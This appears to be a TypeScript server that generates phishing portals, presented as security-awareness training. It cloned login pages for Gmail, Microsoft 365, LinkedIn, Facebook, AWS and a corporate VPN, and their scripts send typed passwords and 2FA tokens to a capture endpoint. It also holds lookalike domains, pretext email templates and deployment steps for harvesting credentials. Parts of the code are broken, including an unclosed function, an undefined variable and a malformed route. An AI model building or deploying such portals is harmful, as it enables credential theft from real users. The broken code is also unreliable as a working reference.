/**
 * SECURITI Phishing Portal Generator
 * Port: 3122
 * Purpose: Generate phishing simulation portals for security awareness training
 */

const PORT = 3122;

interface PhishingPortal {
  id: string;
  name: string;
  category: 'email' | 'social' | 'corporate' | 'banking' | 'cloud' | 'filesharing';
  targetService: string;
  htmlContent: string;
  cssContent: string;
  jsContent: string;
  difficulty: 'basic' | 'realistic' | 'advanced';
  indicators: string[];
  urlPatterns: string[];
  detectionTips: string[];
}

// Portal templates
const portalTemplates: PhishingPortal[] = [
  // EMAIL PROVIDERS
  {
    id: 'gmail-clone',
    name: 'Gmail Login Clone',
    category: 'email',
    targetService: 'Gmail',
    difficulty: 'advanced',
    indicators: ['Check URL carefully', 'Look for HTTPS', 'Verify domain'],
    urlPatterns: ['gmail-login.com', 'gmail-secure.com', 'google-mail.login'],
    detectionTips: ['Google never asks for password via email', 'Always check address bar', 'Use 2FA'],
    htmlContent: `<!DOCTYPE html>
<html>
<head><title>Gmail</title></head>
<body>
<div class="gmail">
  <div class="logo"><img src="https://ssl.gstatic.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Gmail"></div>
  <div class="card">
    <h1>Sign in</h1>
    <p>Use your Google Account</p>
    <form id="loginForm" method="POST">
      <input type="email" name="email" placeholder="Email or phone" required>
      <input type="password" name="password" placeholder="Password" required>
      <button type="submit">Next</button>
    </form>
  </div>
</div>
</body></html>`,
    cssContent: `.gmail{font-family:'Roboto',sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;background:#f0f0f0}.card{background:#fff;padding:40px;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,.1);width:350px}input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}button{width:100%;padding:12px;background:#1a73e8;color:#fff;border:none;border-radius:4px;cursor:pointer}`,
    jsContent: `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();var email=this.email.value;var pass=this.password.value;fetch('/api/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:email,password:pass,portal:'gmail'})});window.location='https://mail.google.com';});`
  },
  {
    id: 'outlook-clone',
    name: 'Microsoft 365 / Outlook Clone',
    category: 'corporate',
    targetService: 'Microsoft 365',
    difficulty: 'advanced',
    indicators: ['Verify Microsoft domain', 'Check for security indicators', 'Look for personal greeting'],
    urlPatterns: ['login-microsoft.com', 'office365-login', 'outlook-secure'],
    detectionTips: ['Microsoft uses personalized emails', 'Check sender email carefully', 'Enable ATP safe links'],
    htmlContent: `<!DOCTYPE html>
<html>
<head><title>Sign in to your account</title></head>
<body>
<div class="ms-login">
  <div class="logo"><img src="https://www.microsoft.com/favicon.ico" alt="Microsoft"></div>
  <h1>Sign in</h1>
  <p class="subtitle">to continue to Outlook</p>
  <form id="loginForm">
    <input type="text" name="login" placeholder="Email, phone, or Skype" required>
    <input type="hidden" name="ppft" value="session_token">
    <button type="submit">Next</button>
  </form>
</div>
</body></html>`,
    cssContent: `.ms-login{font-family:'Segoe UI',sans-serif;display:flex;flex-direction:column;align-items:center;justify-content:center;height:100vh;background:#f2f2f2}.logo img{width:120px;margin-bottom:20px}h1{font-size:24px;font-weight:600}.subtitle{color:#666;margin-bottom:20px}input{width:300px;padding:10px;margin:5px 0;border:1px solid #000}button{width:320px;padding:10px;background:#0067b8;color:#fff;border:none;cursor:pointer}`,
    jsContent: `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();var data={email:this.login.value,portal:'microsoft365'};fetch('/api/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});this.action='/password';this.submit();});`
  },
  
  // SOCIAL MEDIA
  {
    id: 'linkedin-clone',
    name: 'LinkedIn Login Clone',
    category: 'social',
    targetService: 'LinkedIn',
    difficulty: 'realistic',
    indicators: ['URL should be linkedin.com', 'No LinkedIn = suspicious', 'Check for secure connection'],
    urlPatterns: ['linkedin-login', 'secure-linkedin', 'linkedin-verify'],
    detectionTips: ['LinkedIn URLs are always linkedin.com/*', 'Never enter credentials from email links', 'Report suspicious emails'],
    htmlContent: `<!DOCTYPE html>
<html>
<head><title>LinkedIn: Login</title></head>
<body class="li-login">
<div class="container">
  <div class="logo">sup<span style="color:#0a66c2">in</span></div>
  <form id="loginForm">
    <input type="email" name="session_key" placeholder="Email" required>
    <input type="password" name="session_password" placeholder="Password" required>
    <button type="submit">Sign in</button>
  </form>
  <p class="or">or</p>
  <button class="continue">Continue with Google</button>
</div>
</body></html>`,
    cssContent: `.li-login{font-family:-apple-system,system-ui,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#f3f2f0;display:flex;justify-content:center;align-items:center;height:100vh}.container{text-align:center;padding:40px;background:#fff;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,.15)}.logo{font-size:32px;font-weight:bold;margin-bottom:24px}input{display:block;width:280px;padding:12px;margin:10px 0;border:1px solid #000;border-radius:4px}button{width:100%;padding:12px;margin:8px 0;border-radius:24px;font-weight:600;cursor:pointer}.continue{background:transparent;border:1px solid #0a66c2;color:#0a66c2}`,
    jsContent: `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();fetch('/api/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:this.session_key.value,password:this.session_password.value,portal:'linkedin'})});window.location.href='https://www.linkedin.com/feed/';});`
  },
  {
    id: 'facebook-clone',
    name: 'Facebook Login Clone',
    category: 'social',
    targetService: 'Facebook',
    difficulty: 'basic',
    indicators: ['Facebook URL is always facebook.com', 'No padlock icon = danger', 'Typos in URL are common'],
    urlPatterns: ['faceboook-login', 'facebook-secure', 'fb-login-page'],
    detectionTips: ['Enable login alerts', 'Use authenticator app', 'Check recent logins regularly'],
    htmlContent: `<!DOCTYPE html>
<html>
<head><title>Facebook - Log In or Sign Up</title></head>
<body class="fb-login">
<div class="container">
  <h1 class="logo">facebook</h1>
  <form id="loginForm">
    <input type="text" name="email" placeholder="Email or phone number" required>
    <input type="password" name="pass" placeholder="Password" required>
    <button type="submit" value="Log In">
  </form>
  <a href="#">Forgot account?</a>
  <hr>
  <button class="create">Create new account</button>
</div>
</body></html>`,
    cssContent: `.fb-login{font-family:Helvetica,Arial,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh}.container{text-align:center;background:#fff;padding:20px;border-radius:8px;width:396px}.logo{color:#1877f2;font-size:50px;font-weight:bold;margin-bottom:20px}input{width:100%;padding:14px;margin:4px 0;border:1px solid #dddfe2;border-radius:6px;font-size:17px}button[value="Log In"]{width:100%;padding:14px;background:#1877f2;color:#fff;border:none;border-radius:6px;font-size:20px;font-weight:bold;margin-top:10px;cursor:pointer}`,
    jsContent: `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();var data={email:this.email.value,password:this.pass.value,portal:'facebook'};fetch('/api/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});window.location='https://www.facebook.com';});`
  },

  // CLOUD SERVICES
  {
    id: 'aws-console-clone',
    name: 'AWS Console Login Clone',
    category: 'cloud',
    targetService: 'AWS Management Console',
    difficulty: 'advanced',
    indicators: ['AWS always uses aws.amazon.com domains', 'Check for region selector', 'Account ID should be yours'],
    urlPatterns: ['aws-console-login', 'amazon-web-services', 'aws-secure-console'],
    detectionTips: ['MFA is mandatory for root accounts', 'AWS never calls asking for credentials', 'Use IAM Identity Center for SSO'],
    htmlContent: `<!DOCTYPE html>
<html>
<head><title>AWS Management Console</title></head>
<body class="aws-login">
<div class="container">
  <div class="aws-logo">AWS</div>
  <h2>Sign in to your AWS account</h2>
  <form id="loginForm">
    <label>Root user email address</label>
    <input type="email" name="email" placeholder="root@example.com" required>
    <label>Password</label>
    <input type="password" name="password" required>
    <button type="submit">Sign in</button>
  </form>
  <div class="options">
    <a href="#">IAM user sign in →</a>
  </div>
</div>
</body></html>`,
    cssContent: `.aws-login{font-family:'Amazon Ember',Helvetica,sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh}.container{width:360px;padding:32px}.aws-logo{font-size:28px;font-weight:bold;color:#232f3e;margin-bottom:24px}h2{font-size:18px;font-weight:400;margin-bottom:16px}label{display:block;font-size:13px;font-weight:bold;margin:8px 0 4px}input{width:100%;padding:10px;border:1px solid #aaa;border-radius:4px;box-sizing:border-box}button{width:100%;padding:10px;margin-top:16px;background:#ec7211;color:#fff;border:none;border-radius:4px;font-weight:bold;cursor:pointer}`,
    jsContent: `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();fetch('/api/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:this.email.value,password:this.password.value,portal:'aws-console'})});this.action='https://signin.aws.amazon.com/oauth';});`
  },

  // VPN / CORPORATE
  {
    id: 'vpn-portal-clone',
    name: 'Corporate VPN Portal Clone',
    category: 'corporate',
    targetService: 'Cisco AnyConnect / FortiClient VPN',
    difficulty: 'realistic',
    indicators: ['VPN portals use company domain', 'Certificate warnings are critical', 'Unexpected VPN prompts = suspicious'],
    urlPatterns: ['vpn-company', 'remote-access', 'company-vpn-login'],
    detectionTips: ['Only connect via official company apps', 'Verify certificate details', 'Report unexpected VPN prompts to IT'],
    htmlContent: `<!DOCTYPE html>
<html>
<head><title>Company VPN - Remote Access</title></head>
<body class="vpn-login">
<div class="container">
  <div class="header">
    <img src="/logo.png" alt="Company Logo">
    <h1>Secure Remote Access Portal</h1>
  </div>
  <p>Please authenticate to access corporate resources</p>
  <form id="vpnForm">
    <input type="text" name="username" placeholder="Username" required>
    <input type="password" name="password" placeholder="Password" required>
    <input type="text" name="2fa" placeholder="2FA Token (if enabled)">
    <button type="submit">Connect</button>
  </form>
  <div class="footer">
    <p>Need help? Contact IT Support: support@company.com</p>
  </div>
</div>
</body></html>`,
    cssContent: `.vpn-login{font-family:Arial,sans-serif;background:#1a1a2e;display:flex;justify-content:center;align-items:center;height:100vh;color:#fff}.container{background:#16213e;padding:40px;border-radius:8px;width:380px;text-align:center}.header img{max-width:150px;margin-bottom:16px}h1{font-size:20px;margin-bottom:8px}p{color:#888;font-size:14px;margin-bottom:20px}input{width:100%;padding:12px;margin:8px 0;border:1px solid #444;border-radius:4px;background:#0f3460;color:#fff;box-sizing:border-box}button{width:100%;padding:12px;background:#e94560;color:#fff;border:none;border-radius:4px;font-weight:bold;cursor:pointer;margin-top:12px}.footer{margin-top:20px;font-size:12px;color:#666}`,
    jsContent: `document.getElementById('vpnForm').addEventListener('submit',function(e){e.preventDefault();var data={username:this.username.value,password:this.password.value,token:this['2fa'].value,portal:'vpn-corporate'};fetch('/api/capture',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});showLoading('Establishing secure tunnel...');});`
  }
];

// Campaign templates
const campaignTemplates = [
  {
    id: 'urgent-password-reset',
    subjectLine: 'URGENT: Your password expires in 24 hours',
    emailBody: `<p>Dear User,</p><p>Your account password will expire in 24 hours. To avoid service disruption, please update your password immediately.</p><p><a href="PHISHING_LINK">Update Password Now</a></p><p>If you did not request this change, please ignore this email.</p>`,
    senderName: 'IT Security Team',
    senderDomain: 'security-company.com',
    urgencyLevel: 'high',
    psychologicalTriggers: ['Urgency', 'Fear of loss', 'Authority'],
    targetAudience: 'All employees'
  },
  {
    id: 'shared-document',
    subjectLine: '[Shared With You] Q4_Financial_Reports.xlsx',
    emailBody: `<p>Hi,</p><p>I've shared a document with you. Please review at your earliest convenience.</p><p><a href="PHISHING_LINK">Open Document</a></p><p>Thanks,<br>Your Colleague</p>`,
    senderName: 'John Smith',
    senderDomain: 'sharepoint-company.com',
    urgencyLevel: 'medium',
    psychologicalTriggers: ['Curiosity', 'Social proof', 'FOMO'],
    targetAudience: 'Finance team'
  },
  {
    id: 'vpn-update-required',
    subjectLine: 'ACTION REQUIRED: VPN Configuration Update',
    emailBody: `<p>Dear Employee,</p><p>Due to recent security updates, all VPN connections must be reconfigured. Please log in to the VPN portal to update your settings.</p><p>This action is mandatory by EOD Friday.</p><p><a href="PHISHING_LINK">Update VPN Settings</a></p><p>IT Help Desk</p>`,
    senderName: 'IT Helpdesk',
    senderDomain: 'it-company.com',
    urgencyLevel: 'critical',
    psychologicalTriggers: ['Urgency', 'Compliance', 'Fear'],
    targetAudience: 'Remote workers'
  }
];

// Training quiz questions
const quizQuestions = [
  {
    question: 'Which of these is a clear sign of a phishing attempt?',
    options: ['Official-looking logo', 'Urgent language threatening consequences', 'Sender from known domain', 'Personalized greeting with your name'],
    correct: 1,
    explanation: 'Phishers often use urgency and threats to make you act without thinking.'
  },
  {
    question: 'What should you do if you suspect an email is phishing?',
    options: ['Reply asking if it\'s real', 'Click links to check', 'Report to IT/security team', 'Forward to colleagues'],
    correct: 2,
    explanation: 'Always report suspected phishing to your security team for investigation.'
  },
  {
    question: 'Which URL is most likely legitimate?',
    options: ['login.google.com-verify.net', 'accounts.google.com', 'google.login.secure.co', 'google.com.accounts.login'],
    correct: 1,
    explanation: 'Legitimate URLs have the domain name immediately before .com/.org etc.'
  }
];

// Captured credentials storage (simulated)
let capturedCredentials: any[] = [];

// Server
const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
      'Content-Type': 'application/json'
    };
    
    if (req.method === 'OPTIONS') return new Response(null, { status: 204, headers: corsHeaders });
    
    try {
      if (path === '/health' || path === '/') {
        return Response.json({
          status: 'ok',
          service: 'SECURITI Phishing Portal Generator',
          version: '1.0.0',
          port: PORT,
          totalPortals: portalTemplates.length,
          totalCampaigns: campaignTemplates.length,
          categories: ['email', 'social', 'corporate', 'banking', 'cloud', 'filesharing']
        }, { headers: corsHeaders });
      }
      
      // List all portals
      if (path === '/api/portals') {
        const cat = url.searchParams.get('category');
        let filtered = [...portalTemplates];
        if (cat) filtered = filtered.filter(p => p.category === cat);
        
        return Response.json({
          total: filtered.length,
          portals: filtered.map(p => ({
            id: p.id,
            name: p.name,
            category: p.category,
            targetService: p.targetService,
            difficulty: p.difficulty
          }))
        }, { headers: corsHeaders });
      }
      
      // Get specific portal (full details including code)
      if (path.startsWith('/api/portals/') && req.method === 'GET') {
        const id = path.split('/')[3];
        const portal = portalTemplates.find(p => p.id === id);
        if (!portal) return Response.json({ error: 'Portal not found' }, { status: 404, headers: corsHeaders });
        return Response.json(portal, { headers: corsHeaders });
      }
      
      // Generate custom portal
      if (path === '/api/generate' && req.method === 'POST') {
        const body = await req.json();
        const { serviceName, branding, customFields } = body;
        
        const generatedPortal = {
          id: `custom-${Date.now()}`,
          name: `${serviceName} Custom Portal`,
          category: 'custom',
          targetService: serviceName,
          htmlContent: generatePortalHTML(serviceName, branding, customFields),
          cssContent: generatePortalCSS(branding),
          jsContent: generatePortalJS(serviceName),
          difficulty: 'custom',
          indicators: ['Custom generated portal - verify authenticity'],
          urlPatterns: [`${serviceName.toLowerCase().replace(/\s/g, '-')}-login`],
          detectionTips: ['This is a custom template - always verify the actual URL']
        };
        
        return Response.json({
          success: true,
          portal: generatedPortal,
          deploymentInstructions: `
1. Save HTML to web-accessible location
2. Configure capture endpoint to point to your server
3. Test the portal locally first
4. Deploy behind SSL certificate
5. Monitor /api/capture for credential submissions
          `.trim()
        }, { headers: corsHeaders });
      }
      
      // Capture endpoint (receives submitted credentials)
      if (path === '/api/capture/credential' && req.method === 'POST') {
        const body = await req.json();
        const capture = {
          ...body,
          capturedAt: new Date().toISOString(),
          captureId: `CAP-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`
        };
        
        capturedCredentials.push(capture);
        
        console.log(`[PHISHING CAPTURE] ${capture.captureId} - Portal: ${capture.portal}`);
        
        return Response.json({
          success: true,
          captureId: capture.captureId,
          message: 'Credential captured (simulation)',
          note: 'In production, this would trigger alerts and logging'
        }, { headers: corsHeaders });
      }
      
      // Get captured credentials (for reporting)
      if (path === '/api/campaigns/:id/results' && req.method === 'GET') {
        const campaignId = path.split('/')[3];
        
        const campaignCaptures = capturedCredentials.filter(c => 
          c.campaignId === campaignId || !campaignId
        );
        
        return Response.json({
          campaignId,
          totalCaptured: campaignCaptures.length,
          captures: campaignCaptures.map(c => ({
            captureId: c.captureId,
            portal: c.portal,
            timestamp: c.capturedAt,
            hasEmail: !!c.email,
            hasPassword: !!c.password
          })),
          summary: {
            uniqueTargets: new Set(campaignCaptures.map(c => c.email)).size,
            byPortal: Object.entries(
              campaignCaptures.reduce((acc, c) => {
                acc[c.portal] = (acc[c.portal] || 0) + 1;
                return acc;
              }, {} as Record<string, number>)
            )
          }
        }, { headers: corsHeaders });
      }
      
      // Email templates
      if (path === '/api/templates/email') {
        return Response.json({
          total: campaignTemplates.length,
          templates: campaignTemplates
        }, { headers: corsHeaders });
      }
      
      // Training quiz
      if (path === '/api/training/quiz' && req.method === 'GET') {
        const count = parseInt(url.searchParams.get('count') || '3');
        return Response.json({
          questions: quizQuestions.slice(0, count),
          totalAvailable: quizQuestions.length
        }, { headers: corsHeaders });
      }
      
      // Submit quiz answers
      if (path === '/api/training/submit' && req.method === 'POST') {
        const body = await req.json();
        const { answers } = body;
        
        const results = answers.map((a: any, i: number) => ({
          question: quizQuestions[i].question,
          userAnswer: quizQuestions[i].options[a.answer],
          correctAnswer: quizQuestions[i].options[quizQuestions[i].correct],
          isCorrect: a.answer === quizQuestions[i].correct,
          explanation: quizQuestions[i].explanation
        }));
        
        const score = results.filter((r: any) => r.isCorrect).length;
        
        return Response.json({
          score,
          total: results.length,
          percentage: Math.round((score / results.length) * 100),
          results,
          grade: percentage >= 80 ? 'Excellent' : percentage >= 60 ? 'Good' : 'Needs Improvement'
        }, { headers: corsHeaders });
      }
      
      // Analytics
      if (path === '/api/analytics') {
        return Response.json({
          totalPortals: portalTemplates.length,
          totalCampaigns: campaignTemplates.length,
          totalCaptures: capturedCredentials.length,
          byCategory: Object.entries(
            portalTemplates.reduce((acc, p) => {
              acc[p.category] = (acc[p.category] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          byDifficulty: Object.entries(
            portalTemplates.reduce((acc, p) => {
              acc[p.difficulty] = (acc[p.difficulty] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          )
        }, { headers: corsHeaders });
      }
      
      return Response.json({
        error: 'Not Found',
        endpoints: ['GET /health', 'GET /api/portals', 'GET /api/portals/:id', 'POST /api/generate',
                   'POST /api/capture/credential', 'GET /api/campaigns/:id/results',
                   'GET /api/templates/email', 'GET /api/training/quiz', 'POST /api/training/submit',
                   'GET /api/analytics']
      }, { status: 404, headers: corsHeaders });
      
    } catch (error: any) {
      return Response.json({ error: error.message }, { status: 500, headers: corsHeaders });
    }
  }
});

// Helper functions
function generatePortalHTML(service: string, branding: any, fields: any[]): string {
  return `<!DOCTYPE html><html><head><title>${service} - Sign In</title></head><body><div class="login-container"><h1>${branding?.name || service}</h1><form id="loginForm">${fields?.map((f: string) => `<input type="${f.includes('word') ? 'text' : f.toLowerCase().includes('pass') ? 'password' : 'text'}" name="${f}" placeholder="${f}" required>`).join('') || '<input type="email" name="email" placeholder="Email"><input type="password" name="password" placeholder="Password"><button type="submit">Sign In</button>'}</form></div></body></html>`;
}

function generatePortalCSS(branding: any): string {
  const primaryColor = branding?.primaryColor || '#007bff';
  return `body{font-family:sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;background:#f5f5f5}.login-container{background:#fff;padding:40px;border-radius:8px;box-shadow:0 2px 10px rgba(0,0,0,.1)}input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}button{width:100%;padding:12px;background:${primaryColor};color:#fff;border:none;border-radius:4px;cursor:pointer}`;
}

function generatePortalJS(service: string): string {
  return `document.getElementById('loginForm').addEventListener('submit',function(e){e.preventDefault();const fd=new FormData(this);fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(Object.fromEntries(fd),null,2))});window.location.href='#';});`;

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🎣 SECURITI PHISHING PORTAL GENERATOR                      ║
║   ─────────────────────────────                               ║
║   Security Awareness Training Tool                           ║
║                                                               ║
║   Features:                                                   ║
║   • ${portalTemplates.length} Portal Templates                              ║
║   • ${campaignTemplates.length} Email Campaign Templates                    ║
║   • Training Quiz System                                      ║
║   • Credential Capture Simulation                             ║
║   • Multi-Category Coverage                                   ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                           ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

console.log(`[Phishing Portal Generator] Started on http://localhost:${PORT}`);
